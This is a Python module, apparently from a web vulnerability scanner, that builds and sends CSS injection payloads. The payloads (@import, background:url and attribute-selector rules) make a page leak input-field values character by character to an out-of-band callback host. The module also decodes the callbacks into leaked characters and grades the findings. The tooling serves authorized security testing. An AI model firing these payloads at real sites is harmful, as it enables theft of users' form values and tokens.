"""CSS injection as an out-of-band exfiltration channel.

CSS injection is not script execution, so a callback can never prove XSS. It
can prove that attacker-controlled CSS reached the page and caused a network
request, which is recorded as CALLBACK_OBSERVED (tier A), never CONFIRMED.

Two payload shapes are generated at scan time because they carry a per-scan
canary:

  import   @import url("<base>/<token>/<leak>")   -- gated by style-src
  fetch    background:url("<base>/<token>/<leak>") -- gated by img-src
  selector <input[name=x][value^="a"]{background:url(...)} -- img-src, and
           leaks values of adjacent elements without fetching from the CSS
           sink itself.

When no OOB provider is configured the payloads still fire against an inert
.invalid host and the finding is graded honestly as a candidate with an
explicit reason; it is never silently skipped and never upgraded.
"""
from __future__ import annotations

import secrets

import xf_csp

CSS_TOKEN_PREFIX = "c"
# Candidate characters for the attribute-selector chunk. Limited by
# --css-exfil-chars so a single stylesheet stays small.
SELECTOR_ALPHABET = "abcdefghijklmnopqrstuvwxyz0123456789"
INERT_HOST = "https://css-exfil.invalid"


class CssVector:
    """One generated payload plus the metadata needed to decode its hits."""

    def __init__(self, shape, name, payload, base="", token="", charset="",
                 target=None, kind=""):
        self.shape = shape
        self.name = name
        self.payload = payload
        self.base = base
        self.token = token
        self.charset = charset
        self.target = target or {}
        self.kind = kind

    def __repr__(self):
        return "CssVector(%s:%s)" % (self.shape, self.name)


def surface(ctx):
    """Return css_inline / css_block for a css context, else ''.

    The enriched ctx built by xf_points.css_reflection_kind carries an explicit
    ``css_kind`` that reflects where the token actually sits (raw content of the
    <style> element vs a style="" attribute). Fall back to the heuristic when
    that field is absent (older callers).
    """
    if not ctx or (ctx.get("context") or "") != "css":
        return ""
    if ctx.get("css_kind") in ("block", "inline"):
        return "css_" + ctx["css_kind"]
    if (ctx.get("tag") or "").lower() == "style" and not (ctx.get("attr") or ""):
        return "css_block"
    return "css_inline"


def _acquire(state):
    """Return (token, base_url, provider) reusing the blind provider stack."""
    ish = state.get("interactsh")
    if ish is not None and getattr(ish, "available", False):
        flag = ish.new_flag()
        return flag, ish.url_for(flag), "interactsh"
    collab = state.get("collab")
    if collab is not None:
        tok = collab.new_token(CSS_TOKEN_PREFIX)
        return tok, collab.url_for(tok), "collaborator"
    base = state.get("oob_base") or ""
    if base:
        tok = CSS_TOKEN_PREFIX + secrets.token_hex(6)
        return tok, base.rstrip("/") + "/" + tok, "external"
    return "", "", ""


def has_provider(state):
    const = state.get("collab")
    ish = state.get("interactsh")
    return bool(const) or bool(ish and getattr(ish, "available", False)) \
        or bool(state.get("oob_base"))


def _leak_url(base, token, char):
    base = base.rstrip("/")
    if token and not base.endswith(token):
        base = "%s/%s" % (base, token)
    return "%s/%s" % (base, char)


def breakout_for(kind, ctx=None):
    """Prefixes that re-open a valid CSS context before injecting a rule.

    position():
      raw     bare CSS text (a selector/rule slot)            -> no prefix
      comment the reflection sits inside a /* ... */ comment  -> close it
      value   the reflection sits inside a declaration value  -> end the
              declaration (``;``) so a fresh declaration can be injected.
              A style attribute is *always* a declaration block, so inline
              reflections are value position even when empty (``;`` is a
              no-op on an empty attribute).
    """
    ctx = ctx or {}
    if ctx.get("in_comment"):
        return ["*/"]
    if ctx.get("in_value") or kind == "inline":
        return [";"]
    return [""]


def position(ctx, kind):
    """CSS injection position: 'raw' | 'comment' | 'value'."""
    ctx = ctx or {}
    if ctx.get("in_comment"):
        return "comment"
    if ctx.get("in_value") or kind == "inline":
        return "value"
    return "raw"


def _url_quote(ctx):
    """Quote char for url() that cannot collide with the surrounding context.

    A ``style="..."`` attribute is delimited by the same quote character that
    the declaration may use: ``style="color:;background:url("oob")"`` truncates
    at the second ``"``. Use the opposite quote inside url() for attributes;
    bare CSS text (raw block) has no outer quote, so double quotes are safe.
    """
    if (ctx or {}).get("quote") == "single":
        return '"'
    if (ctx or {}).get("quote") == "double":
        return "'"
    return '"'


def fetch_vectors(kind, base, token, ctx=None):
    """Vectors valid for a position: @import needs rule level, a declaration
    (background:url) works even inside a declaration value."""
    ctx = ctx or {}
    probe = _leak_url(base, token, "x")
    q = _url_quote(ctx)
    prefix = breakout_for(kind, ctx)[0]
    vectors = []
    if position(ctx, kind) != "value":
        vectors.append(
            CssVector("import", "import", '%s@import url("%s");' % (prefix, probe),
                      base, token, kind=kind))
        vectors.append(
            CssVector("fetch", "fetch-bg", '%sbody{background:url(%s%s%s)}'
                      % (prefix, q, probe, q), base, token, kind=kind))
    else:
        # Inside a declaration value only a bare declaration is valid CSS;
        # wrapping it in body{...} nests a rule inside a rule and is dropped
        # by real renderers.
        vectors.append(
            CssVector("fetch", "fetch-bg", '%sbackground:url(%s%s%s)'
                      % (prefix, q, probe, q), base, token, kind=kind))
    return vectors


def selector_vector(target, base, token, charset="abcdefgh", kind="block"):
    """Build one attribute-selector stylesheet for a leak target."""
    charset = "".join(dict.fromkeys(charset or SELECTOR_ALPHABET))
    tag = str(target.get("tag") or "").lower()
    name = str(target.get("name") or "")
    ident = str(target.get("id") or "")
    attr = str(target.get("attr") or "value")
    if name:
        target_sel = '%s[name="%s"]' % (tag or "*", name)
    elif ident:
        target_sel = "%s#%s" % (tag or "*", ident)
    else:
        target_sel = tag or "*"
    rules = []
    for ch in charset:
        rules.append('%s[%s^="%s"]{background:url("%s")}'
                     % (target_sel, attr, ch, _leak_url(base, token, ch)))
    prefix = breakout_for(kind, {})[0]
    return CssVector("selector", "selector", prefix + "".join(rules),
                     base, token, charset, target, kind)


def selector_vectors(target, base, token, chars=8, kind="block"):
    """Split the selector payload across --css-exfil-chars chunks."""
    chars = max(1, int(chars or 8))
    return [selector_vector(target, base, token,
                            SELECTOR_ALPHABET[:chars], kind)]


def payloads(surface_name, base, token, chars=8, selector_target=""):
    """Build (name, payload) pairs for one injection surface (compat helper)."""
    kind = "inline" if str(surface_name).endswith("inline") else "block"
    out = [("css:" + v.name, v.payload)
           for v in fetch_vectors(kind, base, token)]
    if selector_target:
        target = {"tag": "input", "name": selector_target, "attr": "value"}
        out.append(("css:selector", selector_vector(
            target, base, token, SELECTOR_ALPHABET[:max(1, int(chars or 8))],
            kind).payload))
    return out


def _own_blob(hit, token):
    return " ".join(str(hit.get(k) or "") for k in
                    ("path", "url", "full-id", "unique-id"))


def _own_chars(vector, hits):
    out = []
    charset = vector.charset or ""
    for hit in hits or []:
        if not isinstance(hit, dict):
            continue
        blob = _own_blob(hit, vector.token)
        if vector.token and vector.token not in blob:
            continue
        seg = blob.split(vector.token, 1)[1] if vector.token in blob else blob
        for ch in seg:
            if ch.isalnum() and (not charset or ch in charset) and ch not in out:
                out.append(ch)
    return "".join(out)


def leaked(vector, hits):
    """Characters decoded from hits that belong to this vector's own token."""
    return _own_chars(vector, hits)


def is_hit(vector, hits):
    """True when any hit contains this vector's token."""
    if not vector.token:
        return False
    return any(isinstance(h, dict) and vector.token in _own_blob(h, vector.token)
               for h in hits or [])


def decode_chars(hits, token):
    vector = CssVector("", "", "", token=token)
    return _own_chars(vector, hits)


def evidence(vector, hits):
    own = [h for h in hits or [] if isinstance(h, dict)
           and vector.token and vector.token in _own_blob(h, vector.token)]
    return {
        "type": "css_exfil",
        "detection_method": "css-exfil",
        "provider": getattr(vector, "provider", "") or "oob",
        "token": vector.token,
        "chars": leaked(vector, hits),
        "shape": vector.shape,
        "target": dict(vector.target or {}),
        "hit_count": len(own),
        "hits": own[:20],
        "verification": "CALLBACK_OBSERVED",
        "note": "CSS exfil proves a fetched stylesheet, never browser-confirmed "
                "script execution",
    }


def deliver(point, opts, state, result, ctx, csp_info=None, send_fn=None,
            limiter=None, factory=None, browser=None):
    """Fire CSS exfil payloads for one reflected css injection point."""
    surface_name = surface(ctx)
    if not surface_name:
        return None
    kind = "block" if surface_name == "css_block" else "inline"
    token, base, provider_name = _acquire(state)
    if not token:
        token = CSS_TOKEN_PREFIX + secrets.token_hex(6)
        base = "%s/%s" % (INERT_HOST, token)
        provider_name = "none"

    # A reflected <style nonce="..."> is authorized by that nonce even under a
    # nonce-only style-src; read it so the feasibility check sees the real gate.
    nonce = xf_csp.nonce_from_tag_attrs(
        (ctx.get("style_tag_attrs") if isinstance(ctx, dict) else "") or "")
    feasible = xf_csp.css_exfil_feasible(
        csp_info or state.get("csp") or {}, oob_url=base, nonce=nonce)

    chars = max(1, int(getattr(opts, "css_exfil_chars", 8) or 8))
    target_name = str(getattr(opts, "css_selector_target", "") or "")

    vectors = fetch_vectors(kind, base, token, ctx)
    if target_name and position(ctx, kind) != "value":
        target = {"tag": target_name, "name": "", "id": "", "attr": "value"}
        # A bare tag selector is valid; try a name selector only when the
        # operator passed something that looks like a field name.
        if not target_name.endswith(("input", "textarea", "select", "form")):
            target = {"tag": "input", "name": target_name, "id": "",
                      "attr": "value"}
        vectors.extend(selector_vectors(target, base, token, chars, kind))

    def shape_ok(vector):
        pos = position(ctx, kind)
        if vector.shape == "selector" and pos == "value":
            return False  # a selector rule cannot live inside a declaration
        if vector.shape == "import" and pos == "value":
            return False  # @import is invalid inside a rule/declaration block
        shapes = feasible.get("shapes")
        if shapes is not None:
            return vector.shape in shapes
        # Fallback for a feasible dict built by an older caller.
        if vector.shape == "import":
            return feasible.get("shape_import", feasible.get("shape_a", True))
        if vector.shape == "fetch":
            return feasible.get("shape_fetch", True)
        return feasible.get("shape_b", True)

    vectors = [v for v in vectors if shape_ok(v)]

    sent = []
    if send_fn is not None:
        for vector in vectors:
            try:
                resp = send_fn(factory, limiter, point, vector.payload, opts,
                               count_block=False)
            except Exception:
                continue
            if not isinstance(resp, Exception):
                sent.append(vector)

    # A CSS url() only fires when a renderer parses the stylesheet. When the
    # browser oracle is available, load the injected page once so reflected
    # CSS can produce its callback without waiting for a victim.
    if browser is not None and sent and provider_name != "none" \
            and feasible.get("feasible"):
        try:
            if getattr(browser, "available", False):
                render = next((v for v in sent if v.shape == "selector"), sent[0])
                browser.verify(point, render.payload, token, "",
                               reuse_token=True)
        except Exception:
            pass

    info = {
        "surface": surface_name,
        "kind": kind,
        "provider": provider_name,
        "token": token if provider_name != "none" else "",
        "chars": chars,
        "selector_target": target_name,
        "nonce": nonce,
        "feasible": feasible,
        "shapes": feasible.get("shapes") or [],
        "csp_verdict": feasible.get("verdict", ""),
        "vectors_sent": len(sent),
        "sent": [v.name for v in sent],
        "hits": [],
        "chars_leaked": "",
        "callback_confirmed": False,
        "vectors": [
            {"shape": v.shape, "name": v.name, "payload": v.payload,
             "charset": v.charset, "target": v.target}
            for v in sent],
    }
    result["css_exfil"] = info

    reason = feasible.get("reason", "")
    if provider_name == "none":
        reason = ("no OOB provider configured; CSS exfil cannot be observed"
                  + ("; %s" % reason if reason else ""))
    detail = "CSS injection at %s (import=%s, fetch=%s, selector=%s); %s" % (
        surface_name, bool(feasible.get("shape_import")),
        bool(feasible.get("shape_fetch")), bool(feasible.get("shape_b")),
        reason)
    verdict = feasible.get("verdict") or ""
    if verdict:
        detail += " | %s" % verdict
    cand = {
        "name": "css:%s" % surface_name,
        "status": "CANDIDATE",
        "context": "css",
        "confidence": 55 if feasible.get("feasible") else 30,
        "detail": detail,
        "css_exfil": True,
        "csp_verdict": verdict,
        "verification_reason": (
            "CSS injection candidate: %s" % (reason or "exfil not observed")),
    }
    if feasible.get("grade_cap"):
        cand["grade_cap"] = feasible["grade_cap"]
    result.setdefault("candidates", []).append(cand)
    result.setdefault("notes", []).append(
        "css exfil: %s vectors=%d provider=%s" % (
            surface_name, len(sent), provider_name))
    return info


def absorb(result, hits):
    """Upgrade a css_exfil record when a provider reports a callback."""
    info = result.get("css_exfil") or {}
    if not info or not hits:
        return False
    token = info.get("token") or ""
    chars = decode_chars(hits, token)
    info["hits"] = list(hits)
    info["chars_leaked"] = chars
    info["callback_confirmed"] = True
    for cand in result.get("candidates") or []:
        if not cand.get("css_exfil"):
            continue
        cand["status"] = "BLIND"
        cand["verification_reason"] = (
            "CSS exfil callback observed (provider=%s, chars=%s); proves the "
            "stylesheet was fetched, never browser-confirmed XSS" % (
                info.get("provider") or "oob", chars or "(none)"))
        cand.setdefault("callback_evidence", {
            "type": "css-exfil", "provider": info.get("provider"),
            "token": token, "chars": chars,
            "hit_count": len(hits),
        })
    return True


def meta(results):
    vectors = hits = 0
    chars = []
    providers = set()
    for r in results or []:
        info = r.get("css_exfil") or {}
        if not info:
            continue
        vectors += int(info.get("vectors_sent") or 0)
        hits += len(info.get("hits") or [])
        if info.get("chars_leaked"):
            chars.append(info["chars_leaked"])
        if info.get("provider"):
            providers.add(info["provider"])
    return {
        "provider": (sorted(providers)[0] if len(providers) == 1
                     else (",".join(sorted(providers)) or "none")),
        "vectors_sent": vectors,
        "hits": hits,
        "chars_leaked": "".join(dict.fromkeys("".join(chars))),
    }
